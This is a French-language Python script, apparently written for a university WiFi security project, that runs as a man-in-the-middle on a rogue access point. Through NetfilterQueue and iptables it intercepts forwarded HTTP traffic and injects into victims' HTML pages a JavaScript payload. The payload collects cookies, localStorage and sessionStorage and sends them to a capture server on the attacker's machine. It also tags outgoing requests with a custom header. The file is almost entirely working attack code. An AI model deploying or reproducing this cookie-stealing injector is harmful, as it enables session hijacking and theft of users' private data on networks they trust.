#!/usr/bin/env python3
"""
NFQueue Packet Modifier - Modification de paquets en temps réel
Projet Sécurité WiFi - Evil Twin / Rogue AP

Ce script intercepte et modifie les paquets HTTP transitant par le Rogue AP.
Utilise NetfilterQueue (NFQueue) comme requis par le cours.

Exigence: "De capturer et modifier les paquets" (page 57)

Usage:
    1. Lancer run.sh pour créer le point d'accès
    2. Dans un autre terminal: sudo python3 nfqueue_modifier.py
    3. Les paquets HTTP seront interceptés et modifiés
"""

import sys
import signal
import argparse
from datetime import datetime

try:
    from netfilterqueue import NetfilterQueue
except ImportError:
    print("[!] Module netfilterqueue non installé")
    print("    Installation: sudo pip3 install NetfilterQueue")
    print("    Dépendance:   sudo apt install libnetfilter-queue-dev")
    sys.exit(1)

try:
    from scapy.all import IP, TCP, Raw, DNS, DNSQR, DNSRR, UDP
except ImportError:
    print("[!] Module scapy non installé")
    print("    Installation: sudo pip3 install scapy")
    sys.exit(1)

import subprocess
import os

# Configuration
QUEUE_NUM = 1
LOG_FILE = "/var/log/rogue_ap/nfqueue_modifications.log"

# Compteurs
stats = {
    'total': 0,
    'http': 0,
    'dns': 0,
    'modified': 0
}

def log_message(msg):
    """Log un message avec timestamp"""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] {msg}"
    print(log_entry)
    try:
        os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
        with open(LOG_FILE, 'a') as f:
            f.write(log_entry + "\n")
    except:
        pass

def setup_iptables():
    """Configure iptables pour rediriger vers NFQueue"""
    rules = [
        # Intercepter le trafic HTTP sortant
        f"iptables -I FORWARD -p tcp --dport 80 -j NFQUEUE --queue-num {QUEUE_NUM}",
        # Intercepter le trafic HTTP entrant
        f"iptables -I FORWARD -p tcp --sport 80 -j NFQUEUE --queue-num {QUEUE_NUM}",
    ]
    
    for rule in rules:
        subprocess.run(rule.split(), capture_output=True)
    
    log_message(f"[+] Règles iptables configurées (queue {QUEUE_NUM})")

def cleanup_iptables():
    """Supprime les règles iptables"""
    rules = [
        f"iptables -D FORWARD -p tcp --dport 80 -j NFQUEUE --queue-num {QUEUE_NUM}",
        f"iptables -D FORWARD -p tcp --sport 80 -j NFQUEUE --queue-num {QUEUE_NUM}",
    ]
    
    for rule in rules:
        subprocess.run(rule.split(), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    log_message("[+] Règles iptables supprimées")

def modify_http_response(payload):
    """
    Modifie les réponses HTTP pour injecter du contenu
    Injecte un script JavaScript qui capture les cookies et les envoie au serveur
    """
    # Configuration du serveur de capture
    capture_server = "192.168.100.1"  # IP du Rogue AP
    capture_port = "8888"
    
    # Script JavaScript pour voler les cookies, localStorage, sessionStorage
    js_injection = f'''
<!-- ROGUE AP INJECTION -->
<script>
(function() {{
    var data = {{
        url: window.location.href,
        cookies: document.cookie,
        localStorage: JSON.stringify(localStorage),
        sessionStorage: JSON.stringify(sessionStorage),
        userAgent: navigator.userAgent,
        timestamp: new Date().toISOString()
    }};
    
    // Envoyer les données au serveur de capture
    var img = new Image();
    img.src = "http://{capture_server}:{capture_port}/capture?data=" + encodeURIComponent(JSON.stringify(data));
    
    // Alternative: fetch (plus fiable)
    try {{
        fetch("http://{capture_server}:{capture_port}/capture", {{
            method: "POST",
            mode: "no-cors",
            body: JSON.stringify(data)
        }});
    }} catch(e) {{}}
}})();
</script>
'''.encode()
    
    # Aussi ajouter une bannière visible (optionnel)
    banner = b'<div style="position:fixed;top:0;left:0;right:0;background:red;color:white;padding:5px;text-align:center;z-index:99999;font-size:12px;">Network Monitored</div>'
    
    injection = js_injection + banner
    
    if b'</head>' in payload:
        modified = payload.replace(b'</head>', injection + b'</head>')
        return modified, True
    elif b'</body>' in payload:
        modified = payload.replace(b'</body>', injection + b'</body>')
        return modified, True
    elif b'<html' in payload.lower():
        # Injecter après <html>
        idx = payload.lower().find(b'<html')
        end_tag = payload.find(b'>', idx) + 1
        modified = payload[:end_tag] + injection + payload[end_tag:]
        return modified, True
    
    return payload, False

def modify_http_request(payload):
    """
    Modifie les requêtes HTTP
    Exemple: Ajoute un header personnalisé
    """
    if b'\r\n\r\n' in payload:
        # Ajouter un header personnalisé
        header_injection = b'X-Rogue-AP: intercepted\r\n'
        modified = payload.replace(b'\r\n\r\n', b'\r\n' + header_injection + b'\r\n', 1)
        return modified, True
    
    return payload, False

def packet_callback(packet):
    """Callback appelé pour chaque paquet intercepté"""
    global stats
    stats['total'] += 1
    
    try:
        # Parser le paquet avec Scapy
        pkt = IP(packet.get_payload())
        
        # Vérifier si c'est du trafic TCP avec données
        if pkt.haslayer(TCP) and pkt.haslayer(Raw):
            payload = pkt[Raw].load
            modified = False
            
            # Trafic HTTP (port 80)
            if pkt[TCP].dport == 80:
                stats['http'] += 1
                # Requête HTTP sortante
                if payload.startswith(b'GET') or payload.startswith(b'POST'):
                    new_payload, modified = modify_http_request(payload)
                    if modified:
                        log_message(f"[HTTP] Requête modifiée: {pkt[IP].src} -> {pkt[IP].dst}")
                        
            elif pkt[TCP].sport == 80:
                stats['http'] += 1
                # Réponse HTTP entrante
                if b'text/html' in payload or b'</html>' in payload.lower():
                    new_payload, modified = modify_http_response(payload)
                    if modified:
                        log_message(f"[HTTP] Réponse modifiée: {pkt[IP].src} -> {pkt[IP].dst}")
            
            # Si modifié, reconstruire le paquet
            if modified:
                stats['modified'] += 1
                pkt[Raw].load = new_payload
                
                # Recalculer les checksums
                del pkt[IP].len
                del pkt[IP].chksum
                del pkt[TCP].chksum
                
                # Envoyer le paquet modifié
                packet.set_payload(bytes(pkt))
        
        # Accepter le paquet (modifié ou non)
        packet.accept()
        
    except Exception as e:
        # En cas d'erreur, accepter le paquet original
        packet.accept()

def signal_handler(sig, frame):
    """Gestion propre de Ctrl+C"""
    print("\n")
    log_message("[*] Arrêt demandé...")
    log_message(f"[*] Statistiques finales:")
    log_message(f"    - Paquets traités: {stats['total']}")
    log_message(f"    - Paquets HTTP: {stats['http']}")
    log_message(f"    - Paquets modifiés: {stats['modified']}")
    cleanup_iptables()
    sys.exit(0)

def main():
    parser = argparse.ArgumentParser(
        description="NFQueue Packet Modifier - Modification de paquets HTTP",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemples:
    sudo python3 nfqueue_modifier.py
    sudo python3 nfqueue_modifier.py --queue 2

Ce script doit être lancé APRÈS run.sh pour intercepter le trafic.
        """
    )
    parser.add_argument('--queue', '-q', type=int, default=1,
                        help='Numéro de queue NFQueue (défaut: 1)')
    
    args = parser.parse_args()
    
    global QUEUE_NUM
    QUEUE_NUM = args.queue
    
    # Vérifier les privilèges root
    if os.geteuid() != 0:
        print("[!] Ce script nécessite les privilèges root")
        print("    Usage: sudo python3 nfqueue_modifier.py")
        sys.exit(1)
    
    # Configurer le signal handler
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    print("""
╔═══════════════════════════════════════════════════════════╗
║         NFQueue Packet Modifier - Rogue AP                ║
║         Modification de paquets en temps réel             ║
╚═══════════════════════════════════════════════════════════╝
    """)
    
    log_message("[*] Démarrage du modificateur de paquets NFQueue")
    log_message(f"[*] Queue number: {QUEUE_NUM}")
    
    # Configurer iptables
    setup_iptables()
    
    # Créer la queue
    nfqueue = NetfilterQueue()
    
    try:
        nfqueue.bind(QUEUE_NUM, packet_callback)
        log_message("[+] NFQueue lié avec succès")
        log_message("[*] En attente de paquets... (Ctrl+C pour arrêter)")
        log_message("[*] Assurez-vous que run.sh est actif avec une victime connectée")
        print()
        
        # Boucle principale
        nfqueue.run()
        
    except Exception as e:
        log_message(f"[!] Erreur: {e}")
        cleanup_iptables()
        sys.exit(1)
    finally:
        nfqueue.unbind()
        cleanup_iptables()

if __name__ == "__main__":
    main()
